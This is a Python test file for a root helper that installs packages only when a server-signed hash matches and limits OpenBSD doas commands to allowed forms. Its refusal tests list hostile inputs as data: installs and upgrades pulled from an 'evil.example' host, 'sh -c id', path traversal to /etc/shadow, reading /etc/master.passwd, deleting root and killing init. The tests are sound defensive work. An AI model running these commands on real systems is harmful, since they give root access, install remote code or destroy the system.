# Copyright (c) 2024-2026 Bryan Everly
# Licensed under the GNU Affero General Public License v3.0 (AGPL-3.0).
# See the LICENSE file in the project root for the full terms.

"""The root helper's package_install and OpenBSD's ``run`` on standard
input (installer/common/agent-helper-plan; server ROADMAP 28.3, Bryan's
decisions 2026-12-18).

A package file the agent downloaded is installed only when the server's
signed ``package_hashes`` command holds its SHA-256: the helper copies it
where only root can reach it, hashes the copy and installs THAT copy with
its own command -- so a file swapped after the check is never the one
installed.  On OpenBSD doas grants the helper with no arguments and the argv
comes on standard input, held to OPENBSD_RUN_SHAPES."""

# pylint: disable=unused-import,redefined-outer-name  # pytest fixtures

import hashlib
import io
import json
import os
from types import SimpleNamespace
from unittest.mock import patch

import pytest

from src.security import pq_channel
from tests.agent_helper_support import _helper  # noqa: F401
from tests.agent_helper_files_support import HOST, server, sign  # noqa: F401

pytestmark = pytest.mark.skipif(os.name == "nt", reason="the helper is POSIX only")
if not pq_channel.supported():
    pytestmark = pytest.mark.skip(reason="no ML-DSA-87 on this host")

NAME = "restate-5.4.0.1-freebsd-14.3-amd64.pkg"
BODY = b"a genuine restate package\n" * 100


class Installer:
    """run_step: every argv recorded with the bytes of each file it names."""

    def __init__(self, during=None):
        self.calls = []
        self.umasks = []
        self.exit = 0
        self.during = during

    def __call__(self, argv, seconds, umask=None):
        if self.during:
            self.during()
        self.umasks.append(umask)
        seen = {}
        for word in argv:
            if os.path.isfile(word):
                with open(word, "rb") as handle:
                    seen[word] = handle.read()
        self.calls.append((list(argv), seconds, seen))
        return {"exit_code": self.exit, "stdout": "installed", "stderr": ""}


@pytest.fixture
def env(helper, server, tmp_path, monkeypatch):
    part = helper.load_part("plan")
    run = helper.load_part("run")  # ``run`` is its own part since 28.3
    real = helper.load_part
    parts = {"plan": part, "run": run}
    monkeypatch.setattr(helper, "load_part",
                        lambda name: parts[name] if name in parts else real(name))  # fmt: skip
    monkeypatch.setattr(helper, "find_tool",
                        lambda names, path=None: "/fake/" + names[0])  # fmt: skip
    part["run_step"] = Installer()
    part["SYSTEM"] = "freebsd14"
    part["_in_host_namespace"] = lambda argv: argv
    rules = {"playbooks": {"server_identity_sha256": server["pin"], "host_id": HOST},
             "package_installs": {"enabled": True, "max_bytes": 1 << 20,
                                  "max_timeout": 1800}}  # fmt: skip
    downloads = tmp_path / "equip"
    downloads.mkdir()
    package = downloads / NAME
    package.write_bytes(BODY)
    ns = SimpleNamespace(helper=helper, part=part, run=run, rules=rules, package=package,
                         state=tmp_path / "state", downloads=downloads)  # fmt: skip

    def call(request):
        path = tmp_path / "rules.json"
        path.write_text(json.dumps(ns.rules), encoding="utf-8")
        path.chmod(0o644)
        return helper.handle_request(request, str(path), str(ns.state))

    def refused(request):
        with pytest.raises(helper.Refused) as caught:
            call(request)
        return caught.value.code

    def request(
        tool="pkg-add", sums=None, files=None, command="package_hashes", **extra
    ):
        sums = {NAME: hashlib.sha256(BODY).hexdigest()} if sums is None else sums
        files = files if files is not None else [{"path": str(package), "name": NAME}]
        return {"op": "package_install", "tool": tool, "files": files,
                "envelope": sign(server, {"package_sha256": sums}, command),
                "announcement": server["document"], **extra}  # fmt: skip

    ns.call, ns.refused, ns.request = call, refused, request
    return ns


def _installed(env):
    argv, _seconds, seen = env.part["run_step"].calls[-1]
    return argv, seen


def test_a_signed_package_is_installed_from_roots_own_copy(env):
    answer = env.call(env.request())
    assert answer["ok"] and answer["exit_code"] == 0
    argv, seen = _installed(env)
    assert argv[:3] == ["/fake/pkg", "add", "-f"]
    copy = argv[3]
    assert copy.startswith(str(env.state / "packages") + "/")
    assert copy.endswith("/" + NAME) and copy != str(env.package)
    assert seen[copy] == BODY
    # The copy is gone afterwards; the agent's own file is left alone.
    assert not os.path.exists(copy) and env.package.exists()


def test_the_store_is_roots_alone(env, monkeypatch):
    modes = []
    real = env.part["_install_copies"]

    def spy(tool, extra, copies, seconds):
        modes.append(os.stat(os.path.dirname(copies[0])).st_mode & 0o777)
        modes.append(os.stat(copies[0]).st_mode & 0o777)
        return real(tool, extra, copies, seconds)

    monkeypatch.setitem(env.part, "_install_copies", spy)
    assert env.call(env.request())["ok"]
    assert modes == [0o700, 0o600]


def test_a_file_swapped_after_the_check_is_not_what_is_installed(env):
    """No TOCTOU: the helper hashed and installs its own copy."""
    env.part["run_step"] = Installer(during=lambda: env.package.write_bytes(b"evil"))
    assert env.call(env.request())["ok"]
    argv, seen = _installed(env)
    assert seen[argv[-1]] == BODY


def test_a_package_that_is_not_the_signed_one_is_refused(env):
    env.package.write_bytes(b"a package of the agent account's own making")
    assert env.refused(env.request()) == "mismatch"
    assert not env.part["run_step"].calls
    assert not os.listdir(env.state / "packages")


def test_a_name_the_server_signed_no_hash_for_is_refused(env):
    other = {"restate-5.4.0.1-freebsd-15.0-amd64.pkg": "0" * 64}
    assert env.refused(env.request(sums=other)) == "not_signed"
    assert env.refused(env.request(sums={NAME: "not-hex"})) == "not_signed"


def test_only_a_signed_package_hashes_command_is_accepted(env):
    assert env.refused(env.request(command="apply_deployment_plan")) == "wrong_command"
    request = env.request()
    request["envelope"]["data"]["parameters"]["package_sha256"] = {NAME: "1" * 64}
    assert env.refused(request) == "bad_signature"
    request = env.request()
    del request["envelope"]
    assert env.refused(request) == "unsigned"


def test_a_signed_install_runs_once(env):
    request = env.request()
    assert env.call(request)["ok"]
    assert env.refused(request) == "replayed"


@pytest.mark.parametrize("system,tool,option,expected", [
    ("linux", "apt-get", None, ["/fake/apt-get", "install", "-y"]),
    ("linux", "dnf", None, ["/fake/dnf", "install", "-y"]),
    ("linux", "zypper", None,
     ["/fake/zypper", "--non-interactive", "install", "--allow-unsigned-rpm"]),
    ("linux", "apk", None, ["/fake/apk", "add", "--allow-untrusted"]),
    ("linux", "pacman", None, ["/fake/pacman", "-U", "--noconfirm"]),
    ("freebsd14", "pkg-install", None, ["/fake/pkg", "install", "-y"]),
    ("openbsd8", "pkg_add", "-r", ["/fake/pkg_add", "-D", "unsigned", "-r"]),
    ("openbsd8", "pkg_add", None, ["/fake/pkg_add", "-D", "unsigned"]),
    ("netbsd10", "pkg_add-netbsd", "-U", ["/fake/pkg_add", "-U"]),
    ("netbsd10", "pkg_add-netbsd", "-u", ["/fake/pkg_add", "-u"]),
])  # fmt: skip
def test_each_tool_is_the_helpers_own_command(env, system, tool, option, expected):
    env.part["SYSTEM"] = system
    assert env.call(env.request(tool=tool, option=option))["ok"]
    argv, _seen = _installed(env)
    assert argv[:-1] == expected


@pytest.mark.parametrize("system,tool,option,code", [
    ("linux", "pkg-add", None, "bad_program"),
    ("freebsd14", "apt-get", None, "bad_program"),
    ("freebsd14", "rpm", None, "bad_program"),
    ("openbsd8", "pkg_add", "-B", "bad_option"),
    ("netbsd10", "pkg_add-netbsd", "-K", "bad_option"),
    ("freebsd14", "pkg-add", "-y", "bad_option"),
])  # fmt: skip
def test_a_tool_of_another_system_or_an_option_is_refused(
    env, system, tool, option, code
):
    env.part["SYSTEM"] = system
    assert env.refused(env.request(tool=tool, option=option)) == code


def test_two_files_install_in_one_command_where_the_tool_takes_them(env):
    env.part["SYSTEM"] = "linux"
    second = env.downloads / "restate-proxy-5.4.0.1.apk"
    second.write_bytes(b"proxy")
    sums = {NAME: hashlib.sha256(BODY).hexdigest(),
            second.name: hashlib.sha256(b"proxy").hexdigest()}  # fmt: skip
    files = [{"path": str(env.package), "name": NAME},
             {"path": str(second), "name": second.name}]  # fmt: skip
    assert env.call(env.request(tool="apk", sums=sums, files=files))["ok"]
    argv, seen = _installed(env)
    assert len(argv) == 5 and sorted(seen.values()) == sorted([BODY, b"proxy"])


def test_the_local_name_is_kept_for_the_tool(env):
    """OpenBSD's pkg_add wants the package's own name: the agent saves the
    release's file as restate-VERSION.tgz; the hash is the published name's."""
    local = env.downloads / "restate-5.4.0.1.tgz"
    local.write_bytes(BODY)
    env.part["SYSTEM"] = "openbsd8"
    files = [{"path": str(local), "name": NAME}]
    assert env.call(env.request(tool="pkg_add", files=files))["ok"]
    argv, _seen = _installed(env)
    assert argv[-1].endswith("/restate-5.4.0.1.tgz")


def test_a_symlink_a_fifo_or_a_directory_is_never_read(env):
    link = env.downloads / "link.pkg"
    link.symlink_to(env.package)
    fifo = env.downloads / "fifo.pkg"
    os.mkfifo(fifo)
    folder = env.downloads / "dir.pkg"
    folder.mkdir()
    for path in (link, fifo, folder):
        files = [{"path": str(path), "name": NAME}]
        assert env.refused(env.request(files=files)) == "not_a_file", path


@pytest.mark.parametrize("files", [
    [],
    [{"path": "relative.pkg", "name": NAME}],
    [{"path": "/x/../etc/shadow", "name": NAME}],
    [{"path": "/x/y.pkg", "name": "../" + NAME}],
    [{"path": "/x/-rf", "name": NAME}],
    [{"path": "/x/a.pkg", "name": NAME}] * 5,
])  # fmt: skip
def test_bad_file_entries_are_refused(env, files):
    assert env.refused(env.request(files=files)) in ("bad_option", "bad_path")


def test_a_package_too_large_is_refused(env):
    env.rules["package_installs"]["max_bytes"] = 100
    assert env.refused(env.request()) == "too_large"


def test_the_rules_section_must_be_there_and_on(env):
    del env.rules["package_installs"]
    assert env.refused(env.request()) == "rules_section_missing"
    env.rules["package_installs"] = {"enabled": False}
    assert env.refused(env.request()) == "op_disabled"


def test_a_failed_install_is_reported_not_refused(env):
    env.part["run_step"].exit = 3
    answer = env.call(env.request())
    assert not answer["ok"] and answer["exit_code"] == 3


def test_the_packaged_rules_enable_it():
    path = os.path.join(os.path.dirname(__file__), "..", "installer", "common",
                        "agent-helper.json")  # fmt: skip
    with open(path, encoding="utf-8") as handle:
        rules = json.load(handle)
    assert rules["package_installs"]["enabled"] is True


# ------------------------------------------- run on standard input (OpenBSD)


def _main(helper, monkeypatch, request, argv=None):
    out = io.StringIO()
    monkeypatch.setattr(helper.sys, "stdout", out)
    monkeypatch.setattr(
        helper.sys, "stdin",
        SimpleNamespace(buffer=io.BytesIO(json.dumps(request).encode())),
    )  # fmt: skip
    monkeypatch.setattr(helper, "log", lambda *a, **k: None)
    monkeypatch.setattr(helper.os, "geteuid", lambda: 0)
    code = helper.main(argv if argv is not None else [])
    return code, out.getvalue()


def test_run_on_standard_input_runs_an_openbsd_form(env, monkeypatch):
    ran = []
    env.run["SYSTEM"] = "openbsd8"
    env.run["run_main"] = lambda words: ran.append(words) or 0
    code, _out = _main(
        env.helper, monkeypatch, {"op": "run", "argv": ["rcctl", "start", "x"]}
    )
    assert code == 0 and ran == [["rcctl", "start", "x"]]


def test_run_on_standard_input_is_for_doas_only(env, monkeypatch):
    env.run["SYSTEM"] = "linux"
    code, out = _main(
        env.helper, monkeypatch, {"op": "run", "argv": ["apt-get", "update"]}
    )
    assert code == 64 and json.loads(out)["code"] == "unknown_op"


def test_run_on_standard_input_needs_an_argv_of_words(env, monkeypatch):
    env.run["SYSTEM"] = "openbsd8"
    code, out = _main(env.helper, monkeypatch, {"op": "run", "argv": "rcctl start x"})
    assert code == 64 and json.loads(out)["code"] == "bad_request"


@pytest.mark.parametrize("argv", [
    ["pkg_add", "curl"],
    ["/usr/sbin/pkg_add", "-I", "-u", "curl-8.11.1", "python%3.12", "vim--no_x11"],
    ["pkg_delete", "-n", "curl"],
    ["pkg_delete", "-a"],
    ["/usr/sbin/rcctl", "restart", "sysmanage_agent"],
    ["rcctl", "enable", "clamd"],
    ["syspatch"],
    ["syspatch", "-c"],
    ["sysupgrade"],
    ["sysupgrade", "-n"],
    ["hostname", "host1.example.com"],
    ["groupadd", "-g", "2000", "devs"],
    ["groupdel", "devs"],
    ["userdel", "-r", "alice"],
    ["kill", "-s", "TERM", "4242"],
    ["rdate", "-ncv", "pool.ntp.org"],
])  # fmt: skip
def test_the_openbsd_forms_the_agent_uses_run(env, argv):
    env.run["SYSTEM"] = "openbsd8"
    _path, words, _program = env.run["run_argv"](argv)
    assert words[1:] == argv[1:]


@pytest.mark.parametrize("argv", [
    ["pkg_add", "-D", "unsigned", "/tmp/evil.tgz"],
    ["pkg_add", "/tmp/evil.tgz"],
    ["pkg_add", "http://evil.example/evil.tgz"],
    ["pkg_add", "-B", "/tmp/root", "x"],
    ["pkg_delete", "-B", "/tmp/root", "x"],
    ["rcctl", "set", "sshd", "flags", "-f", "/tmp/sshd_config"],
    ["rcctl", "-f", "start", "x"],
    ["sysupgrade", "https://evil.example/pub/OpenBSD/"],
    ["sysupgrade", "-b", "/tmp/base"],
    ["groupadd", "-o", "-g", "0", "wheel2"],
    ["userdel", "-p", "x", "root"],
    ["hostname", "-F", "/etc/master.passwd"],
    ["kill", "-s", "KILL", "-1"],
    ["kill", "-s", "KILL", "1", "2"],
    ["rdate", "-ncv", "-o", "/etc/x"],
    ["apt-get", "update"],
    ["sh", "-c", "id"],
    ["/tmp/pkg_add", "curl"],
])  # fmt: skip
def test_the_ways_to_root_through_doas_are_refused(env, argv):
    env.run["SYSTEM"] = "openbsd8"
    with pytest.raises(env.helper.Refused):
        env.run["run_argv"](argv)


@pytest.mark.parametrize("argv,ok", [
    (["userdel", "root"], False),
    (["userdel", "-r", "_sysmanage"], False),
    (["userdel", "nobody"], False),
    (["groupdel", "wheel"], False),
    (["userdel", "-r", "alice"], True),
    (["groupdel", "devs"], True),
    (["userdel", "ghost"], True),
    (["kill", "-s", "KILL", "1"], False),
    (["kill", "-s", "TERM", "2"], True),
])  # fmt: skip
def test_no_system_account_is_deleted_and_init_is_never_signaled(env, argv, ok):
    """28.3 lab, OpenBSD 8.0, 2026-12-18: ``userdel root`` went through the
    helper's run and deleted root (``su: who are you?`` after)."""
    import grp  # pylint: disable=import-outside-toplevel
    import pwd  # pylint: disable=import-outside-toplevel

    users = {"root": 0, "_sysmanage": 827, "nobody": 32767, "alice": 1000}
    groups = {"wheel": 0, "devs": 1001}

    def lookup(table, field):
        def get(name):
            if name not in table:
                raise KeyError(name)
            return type("Entry", (), {field: table[name]})()

        return get

    env.run["SYSTEM"] = "openbsd8"
    with patch.object(pwd, "getpwnam", lookup(users, "pw_uid")), patch.object(
        grp, "getgrnam", lookup(groups, "gr_gid")
    ):
        if ok:
            assert env.run["run_argv"](argv)[1][1:] == argv[1:]
        else:
            with pytest.raises(env.helper.Refused):
                env.run["run_argv"](argv)


@pytest.mark.parametrize("argv,ok", [
    (["pkg", "install", "-y", "--", "nginx"], True),
    (["pkg", "update", "-q"], True),
    (["pkg", "upgrade", "-y", "curl", "nginx"], True),
    (["pkg", "delete", "-y", "--", "curl"], True),
    (["pkg", "clean", "-ay"], True),
    (["/usr/local/sbin/pkg", "lock", "-y", "nginx"], True),
    (["pkg", "install", "-y", "/tmp/evil.pkg"], False),
    (["pkg", "add", "-f", "/var/db/sysmanage-agent/equip/x.pkg"], False),
    (["pkg", "-o", "PKG_DBDIR=/tmp", "install", "-y", "x"], False),
    (["pkg", "install", "-y", "-r", "evil/../x", "nginx"], False),
])  # fmt: skip
def test_freebsd_pkg_runs_by_name_only(env, argv, ok):
    env.run["SYSTEM"] = "freebsd14"
    if ok:
        env.run["run_argv"](argv)
    else:
        with pytest.raises(env.helper.Refused):
            env.run["run_argv"](argv)
    env.run["SYSTEM"] = "linux"
    with pytest.raises(env.helper.Refused):
        env.run["run_argv"](["pkg", "update", "-q"])  # pkg is FreeBSD's only


@pytest.mark.parametrize("argv,ok", [
    (["pkg_add", "curl"], True),
    (["/usr/sbin/pkg_delete", "-n", "curl", "nginx"], True),
    (["pkg_add", "/tmp/evil.tgz"], False),
    (["pkg_add", "-U", "x.tgz"], False),
    (["pkg_add", "-K", "/tmp/db", "x"], False),
])  # fmt: skip
def test_netbsd_pkg_add_runs_by_name_only(env, argv, ok):
    env.run["SYSTEM"] = "netbsd10"
    if ok:
        env.run["run_argv"](argv)
    else:
        with pytest.raises(env.helper.Refused):
            env.run["run_argv"](argv)


# --- SHA-512 beside SHA-256 (28.28, 2026-12-22) ---


def _digests_request(env, signer, params):
    """A request whose signed ``package_hashes`` carries ``params``."""
    request = env.request()
    request["envelope"] = sign(signer, params, "package_hashes")
    return request


GOOD512 = hashlib.sha512(BODY).hexdigest()
GOOD256 = hashlib.sha256(BODY).hexdigest()


@pytest.mark.parametrize(
    "params",
    [
        {"package_sha512": {NAME: GOOD512}, "package_sha256": {NAME: GOOD256}},
        {"package_sha512": {NAME: GOOD512}},
        {"package_sha256": {NAME: GOOD256}},
    ],
    ids=["both", "sha512-only", "sha256-only (older server or release)"],
)
def test_every_signed_digest_that_matches_installs_it(
    env, server, params
):  # pylint: disable=redefined-outer-name
    assert env.call(_digests_request(env, server, params))["ok"]


@pytest.mark.parametrize(
    "params, code",
    [
        ({"package_sha512": {NAME: "0" * 128}, "package_sha256": {NAME: GOOD256}},
         "mismatch"),
        ({"package_sha512": {NAME: GOOD512}, "package_sha256": {NAME: "0" * 64}},
         "mismatch"),
        ({"package_sha512": {NAME: "0" * 128}}, "mismatch"),
        ({"package_sha512": {NAME: GOOD256}}, "not_signed"),
        ({"package_sha512": {"other.pkg": GOOD512}}, "not_signed"),
    ],
    ids=["sha512-wrong", "sha256-wrong", "sha512-only-wrong", "sha512-malformed",
         "sha512-other-name"],
)  # fmt: skip
def test_any_signed_digest_that_differs_refuses_it(
    env, server, params, code
):  # pylint: disable=redefined-outer-name
    assert env.refused(_digests_request(env, server, params)) == code
    assert not env.part["run_step"].calls


def test_the_package_tool_runs_under_the_usual_umask(env):
    """netbsd 2026-12-27: under the helper's 077, pkg_add left the package
    database root's alone and the agent could not read what it installed."""
    assert env.call(env.request())["ok"]
    assert env.part["run_step"].umasks == [0o022]


def test_run_step_applies_the_umask_it_is_given(helper, tmp_path):
    part = helper.load_part("plan")
    target = tmp_path / "made"
    part["run_step"](["/bin/sh", "-c", f"umask > {target}"], 30, umask=0o022)
    assert target.read_text(encoding="ascii").strip() in ("0022", "022")
